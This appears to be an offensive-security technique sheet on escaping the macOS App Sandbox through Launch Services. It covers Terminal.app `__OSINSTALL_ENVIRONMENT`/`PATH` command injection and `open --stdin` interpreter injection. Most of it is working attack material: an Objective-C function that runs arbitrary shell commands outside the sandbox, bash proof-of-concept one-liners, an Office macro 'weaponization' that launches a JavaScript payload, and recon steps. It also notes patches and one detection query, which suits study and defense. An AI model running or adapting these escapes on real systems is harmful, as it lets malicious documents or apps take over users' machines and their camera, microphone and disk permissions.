# macOS App Sandbox Escape — Technique Family

macOS App Sandbox restricts process privs but doesn't prevent sandboxed apps launching other processes via Launch Services (`LSOpenURLsWithRole` / `/usr/bin/open`). Processes spawned via `launchd` not bound by caller's sandbox profile → persistent escape boundary.

## Indicators

- Sandboxed apps can call `LSOpenURLsWithRole` or `open` to launch non-sandboxed system apps
- Processes via `launchd` don't inherit caller's sandbox profile
- Terminal.app (older versions) conditionally skipped env var sanitization when `__OSINSTALL_ENVIRONMENT=1` present
- `open --stdin` feeds file as stdin to launched app; receiving process doesn't check `com.apple.quarantine` on stdin-fed files
- Office apps sandbox typically allows writing files w/ `~$` prefix → stage payloads

---

## Variant 1: `__OSINSTALL_ENVIRONMENT` PATH Injection into Terminal.app

Terminal.app's `TTApplication -init` conditionally stripped env vars based on `__OSINSTALL_ENVIRONMENT` flag. Flag set → sanitization skipped → inject command substitution into `PATH` → shell executes embedded command during Terminal init.

```objc
// BUG: When __OSINSTALL_ENVIRONMENT=1, removeObjectForKey calls skipped
if ([objc_opt_class(r14) isRunningInInstallEnvironment] == 0x0) {
    [rbx removeObjectForKey:@"HOME"];
    [rbx removeObjectForKey:@"USER"];
    [rbx removeObjectForKey:@"LOGNAME"];
    [rbx removeObjectForKey:@"PATH"];
    [rbx removeObjectForKey:@"SHELL"];
}
// Attacker's PATH value passes through to Terminal process unchanged
```

**Attack flow:** sandboxed app → `LSOpenURLsWithRole` Terminal.app → pass `__OSINSTALL_ENVIRONMENT=1` + malicious `PATH` → Terminal skips sanitization → shell init w/ attacker-controlled `PATH` containing `$(<command>)` → code exec in Terminal.app's non-sandboxed context. Inherits Terminal TCC perms (Camera, Microphone, Full Disk Access, Screen Recording).

```objc
void sbxWithShellCommand(NSString *command) {
    FSRef appFSURL;
    NSString *path = @"/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal";
    FSPathMakeRef((const UInt8 *)[path UTF8String], &appFSURL, NULL);

    LSApplicationParameters appParam;
    appParam.version = 0;
    appParam.flags = kLSLaunchDefaults;
    appParam.application = &appFSURL;
    appParam.argv = NULL;

    NSString *finalCommand = [NSString stringWithFormat:@"$(%@)", command];
    NSDictionary *envs = @{
        @"PATH": finalCommand,
        @"__OSINSTALL_ENVIRONMENT": @"1"
    };
    appParam.environment = (__bridge CFDictionaryRef)envs;
    CFArrayRef array = (__bridge CFArrayRef)@[];
    LSOpenURLsWithRole(array, kLSRolesAll, NULL, &appParam, NULL, 0);
}
// Usage: sbxWithShellCommand(@"id > /tmp/pwned.txt");
```

```bash
# Quick validation (sandboxed context)
open -b com.apple.terminal \
  --env __OSINSTALL_ENVIRONMENT=1 \
  --env PATH='$(id > /tmp/sbx_escape_proof.txt)'
cat /tmp/sbx_escape_proof.txt
```

```vb
' Office macro weaponization
Sub AutoOpen()
    MacScript ("do shell script ""open -b com.apple.terminal " & _
        "--env __OSINSTALL_ENVIRONMENT=1 " & _
        "--env PATH='$(/usr/bin/osascript -l JavaScript /path/.apfell.js)'"" ")
End Sub
```

Mitigation applied: Terminal.app patched to ignore `__OSINSTALL_ENVIRONMENT` entirely — stripping unconditional.

---

## Variant 2: Launch Services `--stdin` Interpreter Injection

`/usr/bin/open` spawns processes via `launchd`, not as caller's children → spawned process doesn't inherit sandbox. `--stdin` flag → launched app reads from specified file as stdin. Interpreters launched this way don't check `com.apple.quarantine` on stdin-fed files.

Evolution (each mitigated): LaunchAgents persistence, Archive Utility chain, HOME env override.

**Final `--stdin` technique:**
1. Sandboxed app writes `~$exploit.py` (office sandbox allows `~$` prefix)
2. `open --stdin='~$exploit.py' -a Python`
3. Python.app launches via `launchd` outside sandbox, reads file as stdin
4. `com.apple.quarantine` irrelevant — Python doesn't check quarantine on stdin

```bash
# Drop payload file
echo 'import os; os.system("id > /tmp/stdin_escape_proof.txt")' > '~$exploit.py'

# Launch Python outside sandbox
open --stdin='~$exploit.py' -a Python

cat /tmp/stdin_escape_proof.txt
```

```bash
# Recon
codesign -d --entitlements :- /path/to/app.app  # check sandbox entitlements
ls /Applications/Python*/                         # verify Python.app available
sw_vers -productVersion                           # check macOS version for fix
```

Generalization: works w/ any interpreter launchable via `open -a` accepting code via stdin (Ruby, Perl).

Mitigation applied: later macOS releases restricted `open --stdin` from sandboxed.

---

## Validation

```bash
# Variant 1 — confirm TCC inheritance
open -b com.apple.terminal \
  --env __OSINSTALL_ENVIRONMENT=1 \
  --env PATH='$(id > /tmp/sbx_escape_proof.txt)'
cat /tmp/sbx_escape_proof.txt

# Variant 2 — confirm stdin injection
echo 'open("/tmp/stdin_proof","w").write("escaped")' > '~$exploit.py'
open --stdin='~$exploit.py' -a Python
cat /tmp/stdin_proof

# Detection
log stream --predicate 'process == "Terminal" AND eventMessage CONTAINS "OSINSTALL"' --info
```

## Key Takeaways

- `open`/Launch Services spawning boundary = persistent macOS attack surface; `launchd`-spawned processes don't inherit caller's sandbox
- Env var sanitization must be unconditional — install/recovery flags = attacker-controllable from user space; never gate security logic on them
- TCC permission inheritance amplifies sandbox escapes — Terminal.app = high-value pivot
- Quarantine attribute enforcement has blind spots — interpreter apps fed code via stdin don't check `com.apple.quarantine`
- Sandbox bypass family iteratively patched (LaunchAgents, Archive Utility, HOME override, `--stdin`) → underlying `open` boundary warrants continuous re-evaluation
